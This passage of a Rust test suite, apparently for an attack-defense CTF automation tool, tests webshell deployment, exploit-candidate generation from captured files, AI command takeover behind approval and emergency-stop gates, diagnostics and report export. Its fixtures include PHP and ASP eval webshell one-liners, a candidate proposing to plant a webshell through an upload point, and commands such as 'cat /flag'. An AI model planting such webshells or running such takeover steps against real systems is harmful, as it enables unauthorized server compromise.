    // 目标侧读回 = 全文件 b64（head -c 16 读到全部 4 字节）。
    let probe_echo = base64::engine::general_purpose::STANDARD.encode(rendered.as_bytes());
    let body = format!("OUT {probe_echo} END");
    let (url, srv) = spawn_exec_endpoint(2, body);
    let eid = add_exec_entry(&engine, &t.target_id, &url);
    let v = engine
        .bd_deploy(&eid, "tiny", "/tmp/gc.php", pass, None, None)
        .unwrap();
    assert_eq!(v["write_code"], 200);
    assert_eq!(v["probe_ok"], true, "{v}");
    srv.join().unwrap();
}

/// 缴获利用候选：LLM 臂（lane=small 提示词 + 候选解析 + 模型署名注记）/
/// 未接线机械兜底（参数抠取）/ 输出不可解析兜底 / 空白缴获拒 / 急停罩。
#[test]
fn capture_leverage_llm_mechanical_and_estop() {
    use base64::Engine as _;
    static CAPTURED_REQ: std::sync::Mutex<Option<String>> = std::sync::Mutex::new(None);

    extern "C" fn fake_llm_leverage(
        req: *const c_char,
        _name: *const c_char,
        out: *mut *mut c_char,
    ) -> i32 {
        let r = unsafe { std::ffi::CStr::from_ptr(req) }
            .to_string_lossy()
            .into_owned();
        *CAPTURED_REQ.lock().unwrap() = Some(r);
        let cand = serde_json::json!({
            "title": "upload direct write",
            "method": "POST",
            "url": "<入口地址待补>/upload.php",
            "headers": {"Cookie": "admin=1"},
            "body_template": "f={CMD}",
            "trigger_template": "curl -X POST '{url}' -d 'f=id'",
            "reason": "上传点直写可落 webshell",
        });
        let envp = serde_json::json!({
            "content": cand.to_string(),
            "model": "leverage-fake",
            "usage": {"input_tokens": 5, "output_tokens": 9},
        });
        let s = std::ffi::CString::new(envp.to_string()).unwrap();
        unsafe { *out = s.into_raw() };
        0
    }

    extern "C" fn fake_llm_garbage(
        _req: *const c_char,
        _name: *const c_char,
        out: *mut *mut c_char,
    ) -> i32 {
        let envp = serde_json::json!({
            "content": "抱歉，我无法按要求输出（纯文本拒绝）",
            "model": "leverage-fake",
            "usage": {"input_tokens": 5, "output_tokens": 9},
        });
        let s = std::ffi::CString::new(envp.to_string()).unwrap();
        unsafe { *out = s.into_raw() };
        0
    }

    let b64s = |b: &[u8]| -> String { base64::engine::general_purpose::STANDARD.encode(b) };
    let shell_src = "<?php eval($_POST['gc_cmd']); ?>";

    // LLM 臂：lane=small 进提示词请求；候选解析 + 基址替换 + 模型署名。
    let env = make_env(None);
    let engine = engine_at(&env, Some(fake_llm_leverage), no_estop());
    let t = engine.target_add("TeamA", "10.0.0.7").unwrap();
    let cap = engine
        .capture_add(
            Some(&t.target_id),
            "file",
            "shell.php",
            &b64s(shell_src.as_bytes()),
            None,
            None,
        )
        .unwrap();
    let v = engine
        .capture_leverage(cap["capture_id"].as_str().unwrap(), Some("http://10.1.1.5"))
        .unwrap();
    let req = CAPTURED_REQ.lock().unwrap().clone().unwrap();
    let reqv: serde_json::Value = serde_json::from_str(&req).unwrap();
    assert_eq!(reqv["lane"], "small", "杂务链 lane 进宿主请求: {req}");
    let prompt = reqv["messages"][0]["content"].as_str().unwrap();
    assert!(prompt.contains("shell.php"), "缴获名进提示词");
    assert!(prompt.contains("http://10.1.1.5"), "基址进提示词");
    assert_eq!(v["source"], "llm");
    let cand = &v["candidate"];
    assert_eq!(cand["title"], "upload direct write");
    assert_eq!(cand["method"], "POST");
    assert_eq!(
        cand["url"], "http://10.1.1.5",
        "候选 url 含「待补」→ 操作员基址替换"
    );
    assert_eq!(cand["capture_name"], "shell.php");
    assert!(
        cand["reason"]
            .as_str()
            .unwrap()
            .contains("（模型 leverage-fake）"),
        "模型署名进 reason: {}",
        cand["reason"]
    );
    assert_eq!(cand["headers"]["Cookie"], "admin=1");
    let notes: Vec<String> = v["notes"]
        .as_array()
        .unwrap()
        .iter()
        .map(|n| n.as_str().unwrap().to_string())
        .collect();
    assert!(
        notes.iter().any(|n| n.contains("LLM 候选生成")),
        "{notes:?}"
    );

    // 缴获缺席 / 空白内容拒。
    let e = engine.capture_leverage("cap-ghost", None).unwrap_err();
    assert!(e.contains("缴获不存在"), "{e}");
    let empty_cap = engine
        .capture_add(
            Some(&t.target_id),
            "file",
            "blank.txt",
            &b64s(b"   \n"),
            None,
            None,
        )
        .unwrap();
    let e = engine
        .capture_leverage(empty_cap["capture_id"].as_str().unwrap(), None)
        .unwrap_err();
    assert!(e.contains("空白"), "{e}");

    // 急停罩。
    let estop = std::sync::Arc::new(std::sync::atomic::AtomicBool::new(true));
    let engine_frozen = engine_at(&env, Some(fake_llm_leverage), estop);
    let e = engine_frozen
        .capture_leverage(cap["capture_id"].as_str().unwrap(), None)
        .unwrap_err();
    assert!(e.contains("急停"), "{e}");

    // 未接线 → 机械兜底（参数抠取 gc_cmd → POST 体候选）。
    let env2 = make_env(None);
    let engine2 = engine_at(&env2, None, no_estop());
    let cap2 = engine2
        .capture_add(
            None,
            "response",
            "resp.php",
            &b64s(shell_src.as_bytes()),
            None,
            None,
        )
        .unwrap();
    let v2 = engine2
        .capture_leverage(cap2["capture_id"].as_str().unwrap(), None)
        .unwrap();
    assert_eq!(v2["source"], "mechanical");
    assert_eq!(v2["candidate"]["method"], "POST");
    assert_eq!(v2["candidate"]["body_template"], "gc_cmd=<命令>");
    assert!(
        v2["candidate"]["reason"]
            .as_str()
            .unwrap()
            .contains("gc_cmd"),
        "机械候选点明参数依据"
    );
    assert!(v2["candidate"]["url"] == "<入口地址待补>", "无基址占位");
    let notes2: Vec<String> = v2["notes"]
        .as_array()
        .unwrap()
        .iter()
        .map(|n| n.as_str().unwrap().to_string())
        .collect();
    assert!(notes2.iter().any(|n| n.contains("未接线")), "{notes2:?}");

    // 输出不可解析 → 机械兜底 + 注记。
    let env3 = make_env(None);
    let engine3 = engine_at(&env3, Some(fake_llm_garbage), no_estop());
    let cap3 = engine3
        .capture_add(
            None,
            "terminal",
            "sess.log",
            &b64s(b"whoami\nroot"),
            None,
            None,
        )
        .unwrap();
    let v3 = engine3
        .capture_leverage(cap3["capture_id"].as_str().unwrap(), None)
        .unwrap();
    assert_eq!(v3["source"], "mechanical");
    let notes3: Vec<String> = v3["notes"]
        .as_array()
        .unwrap()
        .iter()
        .map(|n| n.as_str().unwrap().to_string())
        .collect();
    assert!(notes3.iter().any(|n| n.contains("不可解析")), "{notes3:?}");
    // 无触发参数内容 → GET 通用占位候选。
    assert_eq!(v3["candidate"]["method"], "GET");
    assert!(
        v3["candidate"]["reason"]
            .as_str()
            .unwrap()
            .contains("未识别到触发参数"),
        "{}",
        v3["candidate"]["reason"]
    );
}

/// 机械兜底与候选解析单元（纯函数面）：三种触发参数形态抠取 / 无参数
/// 通用占位 / 解析宽容提取（围栏文本包 JSON）/ 缺字段拒 / 非法方法拒。
#[test]
fn leverage_mechanical_and_parse_units() {
    let cases = [
        ("<?php eval($_REQUEST['up']); ?>", "up"),
        ("<?php eval($_POST[\"do_it\"]); ?>", "do_it"),
        ("<% Execute(Request(\"c\")) %>", "c"),
        ("<?php echo Request['x']; ?>", "x"),
    ];
    for (src, want) in cases {
        let (cand, src_tag) = crate::engine::leverage_mechanical("n", src, None);
        assert_eq!(src_tag, crate::model::leverage_source::MECHANICAL);
        assert_eq!(cand["body_template"], format!("{want}=<命令>"), "{src}");
    }
    // 通用占位（无参数形态）。
    let (cand, _) = crate::engine::leverage_mechanical("n", "plain text", None);
    assert_eq!(cand["method"], "GET");
    assert_eq!(cand["body_template"], "");
    assert_eq!(cand["url"], "<入口地址待补>");

    // 解析：围栏文本包 JSON 宽容提取 + 方法归一 + 空 url 基址替换。
    let raw = "前置说明\n```json\n{\"title\":\"t\",\"method\":\"post\",\"url\":\"\",\"body_template\":\"a=1\",\"trigger_template\":\"curl\",\"reason\":\"r\"}\n```\n后缀";
    let v = crate::engine::leverage_parse(raw, "n", Some("http://x")).unwrap();
    assert_eq!(v["method"], "POST", "方法归一大写");
    assert_eq!(v["url"], "http://x", "空 url → 操作员基址");
    // 缺必填字段 → None（机械兜底接手）。
    assert!(crate::engine::leverage_parse("{\"title\":\"t\"}", "n", None).is_none());
    // 非法方法 → None。
    assert!(
        crate::engine::leverage_parse(
            "{\"title\":\"t\",\"method\":\"TRACE!\",\"url\":\"u\",\"body_template\":\"\",\"trigger_template\":\"c\",\"reason\":\"r\"}",
            "n",
            None,
        )
        .is_none()
    );
    // 纯垃圾文本 → None。
    assert!(crate::engine::leverage_parse("no json at all", "n", None).is_none());
}

// ---------------------------------------------------------------------------
// 批次五 A：降级链 v2 逐臂消费 + AI 代班红线
// ---------------------------------------------------------------------------

/// entry:alt 备用端点臂：同目标两入口，首入口黑洞端点（不回包）→ 臂切
/// 备用入口成功；注记带切换轨迹；attempts = 首发 + 备用臂 = 2。
#[test]
fn pipe_degrade_v2_entry_alt_switches_entry() {
    let env = make_env(None);
    let engine = engine_at(&env, None, no_estop());
    let t = engine.target_add("TeamA", "10.0.0.7").unwrap();
    let dead = spawn_blackhole_endpoint();
    let dead_eid = add_exec_entry(&engine, &t.target_id, &dead);
    let (u2, s2) = spawn_exec_endpoint(1, "OUT alive END".to_string());
    let alive_eid = add_exec_entry(&engine, &t.target_id, &u2);
    write_pipe(
        &env,
        &serde_json::json!({
            "schema_version": 1, "pipe_id": "p-alt", "title": "备用端点",
            "risk": "medium", "note": "",
            "steps": [{
                "step_id": "e", "title": "e", "kind": "exec", "args": {"cmd": "id"},
                "expect": {"output_contains": ["alive"]},
                "degrade": ["entry:alt"]
            }]
        }),
    );
    let v = engine
        .pipe_run(
            "p-alt",
            std::slice::from_ref(&t.target_id),
            &[dead_eid],
            None,
            None,
            None,
            &BTreeMap::new(),
            false,
        )
        .unwrap();
    let rid = v["runs"][0]["run_id"].as_str().unwrap().to_string();
    let r = wait_terminal(&engine, &rid);
    assert_eq!(r["status"], "done", "{}", r["notes"]);
    assert_eq!(r["steps"][0]["attempts"], 2, "首发 + 备用端点臂 = 2");
    let notes = notes_join(&r);
    assert!(notes.contains("备用端点臂切换入口"), "{notes}");
    assert!(!alive_eid.is_empty());
    let _ = s2.join().unwrap();
}

/// 注记数组拼接（三处复用）。
fn notes_join(r: &serde_json::Value) -> String {
    r["notes"]
        .as_array()
        .map(|a| {
            a.iter()
                .map(|n| n.as_str().unwrap_or_default())
                .collect::<Vec<_>>()
                .join("\n")
        })
        .unwrap_or_default()
}

/// ai:takeover 红线三闸（运行期两闸 + 无模型回落）。端点回显固定必败
/// 体（不含 expect 关键词——首发恒败，代班臂真实触发；代班生成命令落同
/// 端点同样必败——「代班执行过」与「修好了」分开断言）：
/// ① 契约 ack + 当场 allow + fake LLM → taken_over=true + 代班执行注记；
/// ② allow=false（不批）→ 停步告警注记「永不静默接管」，不代班；
/// ③ 无模型 host → 代班失败停步告警。
#[test]
fn pipe_takeover_redline_gates() {
    let env = make_env(None);
    let t0 = engine_at(&env, None, no_estop());
    let t = t0.target_add("TeamA", "10.0.0.7").unwrap();
    // 三台引擎（①②③）先后打同端点：①首发+代班=2 请求、②③各 1 → 恰 4。
    // accepts 必须给精确值——端点收满才退出，多给会让尾部 join 永久阻塞。
    let (u, s) = spawn_exec_endpoint(4, "OUT TFAIL END".to_string());
    let eid = add_exec_entry(&t0, &t.target_id, &u);
    let mk_pipe = |pipe_id: &str| {
        let mut v = serde_json::json!({
            "schema_version": 1, "pipe_id": pipe_id, "title": "代班",
            "risk": "high", "note": "",
            "steps": [{
                "step_id": "e", "title": "e", "kind": "exec", "args": {"cmd": "broken-cmd"},
                "expect": {"output_contains": ["TAKEOVER-MARK"]},
                "degrade": ["ai:takeover"]
            }]
        });
        v["takeover_ack"] = serde_json::json!(true);
        write_pipe(&env, &v);
    };
    extern "C" fn fake_llm_takeover(
        _req: *const c_char,
        _name: *const c_char,
        out: *mut *mut c_char,
    ) -> i32 {
        let envp = serde_json::json!({
            "content": "id; echo fallback",
            "model": "takeover-fake",
            "usage": {"input_tokens": 5, "output_tokens": 4},
        });
        let cs = std::ffi::CString::new(envp.to_string()).unwrap();
        unsafe { *out = cs.into_raw() };
        0
    }
    // ① ack + allow → 代班执行（端点仍回必败体 → 步骤仍败，但代班标记成立）。
    mk_pipe("p-tk1");
    let eng = engine_at(&env, Some(fake_llm_takeover), no_estop());
    let v = eng
        .pipe_run(
            "p-tk1",
            std::slice::from_ref(&t.target_id),
            std::slice::from_ref(&eid),
            None,
            None,
            None,
            &BTreeMap::new(),
            true,
        )
        .unwrap();
    let rid = v["runs"][0]["run_id"].as_str().unwrap().to_string();
    let r = wait_terminal(&eng, &rid);
    assert_eq!(
        r["status"],
        "failed",
        "代班执行≠修好——必败端点仍败 {}",
        notes_join(&r)
    );
    assert_eq!(r["steps"][0]["taken_over"], true, "代班标记待修");
    assert_eq!(r["steps"][0]["attempts"], 2, "首发 + 代班臂");
    let notes = notes_join(&r);
    assert!(notes.contains("AI 代班执行"), "{notes}");
    assert!(notes.contains("标记待修"), "{notes}");
    // ② ack 过但 allow=false（不批）→ 停步告警永不接管。
    mk_pipe("p-tk2");
    let eng2 = engine_at(&env, Some(fake_llm_takeover), no_estop());
    let v = eng2
        .pipe_run(
            "p-tk2",
            std::slice::from_ref(&t.target_id),
            std::slice::from_ref(&eid),
            None,
            None,
            None,
            &BTreeMap::new(),
            false,
        )
        .unwrap();
    let rid = v["runs"][0]["run_id"].as_str().unwrap().to_string();
    let r = wait_terminal(&eng2, &rid);
    assert_eq!(r["status"], "failed");
    assert_eq!(r["steps"][0]["taken_over"], false, "未过闸不代班");
    assert_eq!(r["steps"][0]["attempts"], 1, "不批不再消耗臂");
    let notes = notes_join(&r);
    assert!(
        notes.contains("未过审批闸") && notes.contains("永不静默接管"),
        "{notes}"
    );
    // ③ 无模型 host → 代班失败停步告警（诚实降级，无模型回落）。
    mk_pipe("p-tk3");
    let eng3 = engine_at(&env, None, no_estop());
    let v = eng3
        .pipe_run(
            "p-tk3",
            std::slice::from_ref(&t.target_id),
            std::slice::from_ref(&eid),
            None,
            None,
            None,
            &BTreeMap::new(),
            true,
        )
        .unwrap();
    let rid = v["runs"][0]["run_id"].as_str().unwrap().to_string();
    let r = wait_terminal(&eng3, &rid);
    assert_eq!(r["status"], "failed");
    assert_eq!(r["steps"][0]["taken_over"], false, "代班失败不留标记");
    assert_eq!(r["steps"][0]["attempts"], 1, "LLM 调用失败不计入尝试");
    let notes = notes_join(&r);
    assert!(
        notes.contains("AI 代班失败") && notes.contains("停步告警"),
        "{notes}"
    );
    let _ = s.join().unwrap();
}

/// 代班输出解析面：剥代码围栏取首非空行 / NOIDEA 拒 / 围栏空拒 / 空串拒 / 超长拒。
#[test]
fn takeover_parse_cmd_basics() {
    assert_eq!(
        crate::engine::takeover_parse_cmd("```bash\necho hi\n```"),
        Some("echo hi".to_string())
    );
    assert_eq!(
        crate::engine::takeover_parse_cmd("cat /flag"),
        Some("cat /flag".to_string())
    );
    assert_eq!(crate::engine::takeover_parse_cmd("NOIDEA"), None);
    assert_eq!(crate::engine::takeover_parse_cmd("```sh\n```"), None);
    assert_eq!(crate::engine::takeover_parse_cmd(""), None);
    assert_eq!(crate::engine::takeover_parse_cmd("   "), None);
    let long = "x".repeat(3000);
    assert_eq!(crate::engine::takeover_parse_cmd(&long), None);
}

// ---------------------------------------------------------------------------
// 批次五 B：诊断巡检闭环（机械首坏步先行 + AI 臂 + 红线）
// ---------------------------------------------------------------------------

/// 假 LLM：合法诊断结论（root_cause + data 级修订提案）。
extern "C" fn fake_llm_diag_ok(
    _req: *const c_char,
    _name: *const c_char,
    out: *mut *mut c_char,
) -> i32 {
    let concl = serde_json::json!({
        "root_cause": "端点回显体与 expect 断言不符",
        "proposal_kind": "data",
        "proposal_pipe": {"schema_version": 1, "pipe_id": "p-diag", "title": "诊断",
            "risk": "high", "note": "",
            "steps": [{"step_id": "e", "title": "e", "kind": "exec",
                "args": {"cmd": "id"}, "expect": {"output_contains": ["boom"]},
                "on_fail": "abort"}]},
        "advice": "改 expect 或换端点",
    });
    let envp = serde_json::json!({
        "content": concl.to_string(),
        "model": "diag-fake",
        "usage": {"input_tokens": 21, "output_tokens": 30},
    });
    let cs = std::ffi::CString::new(envp.to_string()).unwrap();
    unsafe { *out = cs.into_raw() };
    0
}

/// 假 LLM：不可解析文本（触发机械回落）。
extern "C" fn fake_llm_diag_junk(
    _req: *const c_char,
    _name: *const c_char,
    out: *mut *mut c_char,
) -> i32 {
    let envp = serde_json::json!({
        "content": "抱歉，我无法给出结论。",
        "model": "diag-fake",
        "usage": {"input_tokens": 21, "output_tokens": 3},
    });
    let cs = std::ffi::CString::new(envp.to_string()).unwrap();
    unsafe { *out = cs.into_raw() };
    0
}

/// 构造终态失败实例：单 exec 步端点回显不含 expect 关键词 → failed。
fn setup_failed_diag_run(env: &TestEnv) -> (String, String, std::thread::JoinHandle<Vec<String>>) {
    let t0 = engine_at(env, None, no_estop());
    let t = t0.target_add("TeamA", "10.0.0.7").unwrap();
    // accepts 精确 1——端点收满才退出，多给会让测试尾部 join 永久阻塞。
    let (u, s) = spawn_exec_endpoint(1, "OUT boom END".to_string());
    let eid = add_exec_entry(&t0, &t.target_id, &u);
    write_pipe(
        env,
        &serde_json::json!({
            "schema_version": 1, "pipe_id": "p-diag", "title": "诊断",
            "risk": "high", "note": "",
            "steps": [{
                "step_id": "e", "title": "e", "kind": "exec", "args": {"cmd": "id"},
                "expect": {"output_contains": ["MAGIC"]}, "on_fail": "abort"
            }]
        }),
    );
    let v = t0
        .pipe_run(
            "p-diag",
            std::slice::from_ref(&t.target_id),
            std::slice::from_ref(&eid),
            None,
            None,
            None,
            &BTreeMap::new(),
            false,
        )
        .unwrap();
    let rid = v["runs"][0]["run_id"].as_str().unwrap().to_string();
    wait_terminal(&t0, &rid);
    (rid, eid, s)
}

/// 诊断三臂全链：①无模型回落（机械直出）；②AI 臂解析（结论+模型标签+
/// 红线——提案只落档，契约文件字节不变）；③不可解析回落机械。
#[test]
fn diag_run_mechanical_first_and_ai_arms() {
    let env = make_env(None);
    let (rid, _eid, srv) = setup_failed_diag_run(&env);
    let pipes_file = env.config_dir.join("pipes").join("p-diag.json");
    let before = std::fs::read(&pipes_file).unwrap();

    // ① 无模型 host——机械结论直出（ai 缺席 + 未接线注记 + 诊断档落盘）。
    let eng1 = engine_at(&env, None, no_estop());
    let d1 = eng1.diag_run(&rid).unwrap();
    assert_eq!(d1["first_bad_step"], "e", "{}", d1);
    assert_eq!(d1["ai_available"], false);
    let symptoms = d1["symptoms"].as_array().unwrap();
    let joined = symptoms
        .iter()
        .map(|x| x.as_str().unwrap_or_default())
        .collect::<Vec<_>>()
        .join("\n");
    assert!(joined.contains("expect 未命中子串"), "{joined}");
    assert!(joined.contains("MAGIC"), "{joined}");
    let notes = d1["notes"].as_array().unwrap();
    let njoined = notes
        .iter()
        .map(|x| x.as_str().unwrap_or_default())
        .collect::<Vec<_>>()
        .join("\n");
    assert!(
        njoined.contains("未接线") && njoined.contains("机械结论直出"),
        "{njoined}"
    );
    let diag_dir = env.data_dir.join("attack").join("diagnostics");
    assert!(diag_dir.is_dir(), "诊断档目录落盘");
    // 源实例注记留痕 + 红线文案。
    let r = eng1.pipe_run_get(&rid).unwrap();
    let rnotes = r["notes"].as_array().unwrap();
    let rj = rnotes
        .iter()
        .map(|x| x.as_str().unwrap_or_default())
        .collect::<Vec<_>>()
        .join("\n");
    assert!(
        rj.contains("诊断已出档") && rj.contains("提案永不自动应用"),
        "{rj}"
    );

    // ② AI 臂解析——结论在档 + 模型标签；红线：契约文件字节不变。
    let eng2 = engine_at(&env, Some(fake_llm_diag_ok), no_estop());
    let d2 = eng2.diag_run(&rid).unwrap();
    assert_eq!(d2["ai_available"], true, "{}", d2);
    let ai = d2["ai"].as_object().unwrap();
    assert_eq!(ai["root_cause"], "端点回显体与 expect 断言不符");
    assert_eq!(ai["proposal_kind"], "data");
    assert_eq!(ai["model"], "diag-fake");
    assert!(ai["proposal_pipe"].is_object(), "修订草稿随档（不落契约）");
    let after = std::fs::read(&pipes_file).unwrap();
    assert_eq!(before, after, "红线：诊断永不改契约文件");

    // ③ 不可解析输出——机械回落（ai 缺席 + 注记）。
    let eng3 = engine_at(&env, Some(fake_llm_diag_junk), no_estop());
    let d3 = eng3.diag_run(&rid).unwrap();
    assert_eq!(d3["ai_available"], false);
    let notes3 = d3["notes"].as_array().unwrap();
    let nj3 = notes3
        .iter()
        .map(|x| x.as_str().unwrap_or_default())
        .collect::<Vec<_>>()
        .join("\n");
    assert!(
        nj3.contains("不可解析") && nj3.contains("机械结论直出"),
        "{nj3}"
    );
    let _ = srv.join().unwrap();
}

/// 诊断边界拒：running 实例拒诊 / 全绿实例拒诊。
#[test]
fn diag_run_rejects_running_and_clean_runs() {
    let env = make_env(None);
    let eng = engine_at(&env, None, no_estop());
    let dir = env.data_dir.join("attack").join("pipe_runs");
    std::fs::create_dir_all(&dir).unwrap();
    let mk_step = |ok: bool| crate::model::PipeRunStep {
        step_id: "e".into(),
        title: "e".into(),
        kind: "exec".into(),
        ok,
        expect_ok: ok,
        attempts: 1,
        code: Some(200),
        latency_ms: Some(1),
        output: "OUT x END".into(),
        output_truncated: false,
        error: None,
        taken_over: false,
    };
    let mk_run = |run_id: &str, status: &str, ok: bool| crate::model::PipeRun {
        schema_version: 1,
        run_id: run_id.into(),
        pipe_id: "p-x".into(),
        pipe_title: "x".into(),
        risk: "high".into(),
        status: status.into(),
        entry_id: None,
        target_id: Some("t".into()),
        steps_total: 1,
        started_ms: 1,
        finished_ms: Some(2),
        ok,
        steps: vec![mk_step(ok)],
        notes: Vec::new(),
    };
    crate::store::PipeRunStore::save(&dir, &mk_run("r-run", "running", false)).unwrap();
    crate::store::PipeRunStore::save(&dir, &mk_run("r-ok", "done", true)).unwrap();
    let e1 = eng.diag_run("r-run").unwrap_err();
    assert!(e1.contains("仍在执行中"), "{e1}");
    let e2 = eng.diag_run("r-ok").unwrap_err();
    assert!(e2.contains("无失败步骤"), "{e2}");
}

/// 诊断结论解析面：围栏剥离 / root_cause 缺席拒 / 未知 proposal_kind 拒 /
/// kind=data 但 proposal_pipe 非对象拒 / kind=code 放行。
#[test]
fn diag_parse_basics() {
    let good = r#"{"root_cause":"x","proposal_kind":"code","proposal_pipe":null}"#;
    assert!(crate::engine::diag_parse(good).is_some());
    let fenced = "```json\n{\"root_cause\":\"y\",\"proposal_kind\":\"data\",\"proposal_pipe\":{\"a\":1}}\n```";
    let v = crate::engine::diag_parse(fenced).unwrap();
    assert_eq!(v["root_cause"], "y");
    assert_eq!(v["proposal_pipe"]["a"], 1);
    assert!(
        crate::engine::diag_parse("{\"proposal_kind\":\"code\"}").is_none(),
        "缺 root_cause"
    );
    assert!(
        crate::engine::diag_parse("{\"root_cause\":\"\",\"proposal_kind\":\"code\"}").is_none(),
        "空根因"
    );
    assert!(
        crate::engine::diag_parse("{\"root_cause\":\"x\",\"proposal_kind\":\"weird\"}").is_none(),
        "未知 proposal_kind"
    );
    assert!(
        crate::engine::diag_parse(
            "{\"root_cause\":\"x\",\"proposal_kind\":\"data\",\"proposal_pipe\":\"str\"}"
        )
        .is_none(),
        "data 级但提案非对象"
    );
    assert!(crate::engine::diag_parse("no json").is_none());
}

// ===========================================================================
// 批次五 C：复盘 + 赛后战报导出
// ===========================================================================

/// 复盘机械统计与台账同源（种子面逐项对账）+ 无模型回落（叙事缺席 +
/// 未接线注记）+ estop 闸（冻结中诚实拒绝）。
#[test]
fn recap_run_stats_same_source_and_no_model_fallback() {
    let env = make_env(None);
    let p = paths_of(&env);
    p.ensure().unwrap();
    // 用量台账：今日一行（引擎构造期装载内存副本——须先写盘再建引擎）。
    let today = crate::timeutil::utc_date_key(crate::timeutil::now_ms());
    let ledger_raw = format!(
        r#"{{"days": {{"{t}": {{"input_tokens": 11, "output_tokens": 22, "llm_calls": 3}}}}}}"#,
        t = today
    );
    std::fs::write(p.usage_file(), ledger_raw).unwrap();
    let eng = engine_at(&env, None, no_estop());

    // 议题 ×2（pending / analyzed 各一）。
    let seed = |path: &str, md5: &str, status: &str| {
        let mut issue = crate::model::Issue::new(
            crate::model::LOCAL_TARGET_ID,
            path,
            "s-eval-request",
            crate::rules::layer::STRONG,
            md5,
            "scan-c",
        );
        issue.status = status.to_string();
        eng.with_issues_mut(|s| s.replace(issue.clone())).unwrap();
    };
    seed("a.php", "m-a", crate::model::issue_status::PENDING);
    seed("b.php", "m-b", crate::model::issue_status::ANALYZED);

    // 得分物 ×1（pending）。
    let flag = crate::model::Flag {
        schema_version: crate::model::SCHEMA_VERSION,
        flag_id: "f-1".into(),
        target_id: crate::model::LOCAL_TARGET_ID.into(),
        content: "flag{t}".into(),
        state: crate::model::flag_state::PENDING.into(),
        attempts: 0,
        last_error: None,
        channel_at_ms: None,
        last_resp: None,
        note: None,
        round: None,
        first_seen_ms: 1,
        updated_ms: 1,
    };
    crate::store::FlagStore::save(&p.flags_dir(), &flag).unwrap();

    // 终态成功流水线实例 ×1。
    let mk_step = |ok: bool| crate::model::PipeRunStep {
        step_id: "e".into(),
        title: "e".into(),
        kind: "exec".into(),
        ok,
        expect_ok: ok,
        attempts: 1,
        code: Some(200),
        latency_ms: Some(1),
        output: "OUT x END".into(),
        output_truncated: false,
        error: None,
        taken_over: false,
    };
    let run = crate::model::PipeRun {
        schema_version: 1,
        run_id: "r-c1".into(),
        pipe_id: "p-c".into(),
        pipe_title: "c".into(),
        risk: "high".into(),
        status: "done".into(),
        entry_id: None,
        target_id: Some("t".into()),
        steps_total: 1,
        started_ms: 1,
        finished_ms: Some(2),
        ok: true,
        steps: vec![mk_step(true)],
        notes: Vec::new(),
    };
    crate::store::PipeRunStore::save(&p.pipe_runs_dir(), &run).unwrap();

    // 无模型 host：机械统计直出（叙事缺席 + 未接线回落注记）。
    let r = eng.recap_run().unwrap();
    assert!(r.get("narrative").is_none(), "无模型不得有叙事");
    assert!(
        r["notes"]
            .as_array()
            .unwrap()
            .iter()
            .any(|n| n.as_str().unwrap().contains("未接线")),
        "notes 须带未接线注记: {:?}",
        r["notes"]
    );
    let stats = &r["stats"];
    assert_eq!(stats["issues"]["total"], 2);
    assert_eq!(stats["issues"]["by_status"]["pending"], 1);
    assert_eq!(stats["issues"]["by_status"]["analyzed"], 1);
    assert_eq!(stats["flags"]["total"], 1);
    assert_eq!(stats["flags"]["by_state"]["pending"], 1);
    assert_eq!(stats["pipes"]["total"], 1);
    assert_eq!(stats["pipes"]["terminal"], 1);
    assert_eq!(stats["pipes"]["ok"], 1);
    assert_eq!(stats["pipes"]["ok_rate_pct"], 100);
    assert_eq!(stats["usage"]["input_tokens"], 11);
    assert_eq!(stats["usage"]["output_tokens"], 22);
    assert_eq!(stats["usage"]["llm_calls"], 3);

    // estop 闸：冻结中诚实拒绝。
    let eng_frozen = engine_at(&env, None, Arc::new(AtomicBool::new(true)));
    let e = eng_frozen.recap_run().unwrap_err();
    assert!(e.contains("急停"), "{e}");
}

/// 战报导出七件套：目录完整性逐一断言 + 数据面零改动 + 重复导出新目录
/// 不覆盖 + estop 不绑架（LLM 零参与——机械拼装）。
#[test]
fn dossier_export_tree_idempotent_and_estop_free() {
    let env = make_env(None);
    let p = paths_of(&env);
    p.ensure().unwrap();
    let eng = engine_at(&env, None, no_estop());

    let seed = |path: &str, md5: &str, status: &str| -> crate::model::Issue {
        let mut issue = crate::model::Issue::new(
            crate::model::LOCAL_TARGET_ID,
            path,
            "s-eval-request",
            crate::rules::layer::STRONG,
            md5,
            "scan-c",
        );
        issue.status = status.to_string();
        eng.with_issues_mut(|s| s.replace(issue.clone())).unwrap();
        issue
    };
    seed("a.php", "m-a", crate::model::issue_status::PENDING);
    let analyzed = seed("b.php", "m-b", crate::model::issue_status::ANALYZED);

    let flag = crate::model::Flag {
        schema_version: crate::model::SCHEMA_VERSION,
        flag_id: "f-1".into(),
        target_id: crate::model::LOCAL_TARGET_ID.into(),
        content: "flag{t}".into(),
        state: crate::model::flag_state::PENDING.into(),
        attempts: 0,
        last_error: None,
        channel_at_ms: None,
        last_resp: None,
        note: None,
        round: None,
        first_seen_ms: 1,
        updated_ms: 1,
    };
    crate::store::FlagStore::save(&p.flags_dir(), &flag).unwrap();

    let run = crate::model::PipeRun {
        schema_version: 1,
        run_id: "r-c1".into(),
        pipe_id: "p-c".into(),
        pipe_title: "c".into(),
        risk: "high".into(),
        status: "done".into(),
        entry_id: None,
        target_id: Some("t".into()),
        steps_total: 1,
        started_ms: 1,
        finished_ms: Some(2),
        ok: true,
        steps: vec![crate::model::PipeRunStep {
            step_id: "e".into(),
            title: "e".into(),
            kind: "exec".into(),
            ok: true,
            expect_ok: true,
            attempts: 1,
            code: Some(200),
            latency_ms: Some(1),
            output: "OUT x END".into(),
            output_truncated: false,
            error: None,
            taken_over: false,
        }],
        notes: Vec::new(),
    };
    crate::store::PipeRunStore::save(&p.pipe_runs_dir(), &run).unwrap();

    let today = crate::timeutil::utc_date_key(crate::timeutil::now_ms());
    let ledger_raw = format!(
        r#"{{"days": {{"{t}": {{"input_tokens": 11, "output_tokens": 22, "llm_calls": 3}}}}}}"#,
        t = today
    );
    std::fs::write(p.usage_file(), ledger_raw).unwrap();

    // 研判档（analysis_file 批次二预留消费点启用）：给 analyzed 议题一份结论。
    let (fields, meta) = crate::judge::strong_direct(
        &analyzed.issue_id,
        &analyzed.path,
        "s-eval-request",
        None,
        "probe",
        "fp",
        1,
    );
    crate::store::AnalysisStore::new(&p.analysis_dir())
        .append(&analyzed, crate::model::AnalysisRecord { fields, meta })
        .unwrap();

    // 先复盘一次（产生 recap_run 关键事件 → timeline/audit 有料）。
    eng.recap_run().unwrap();

    // 导出①：目录完整性七件套逐一断言。
    let v1 = eng.dossier_export().unwrap();
    assert_eq!(v1["exported"], true);
    let dir1 = std::path::PathBuf::from(v1["dir"].as_str().unwrap());
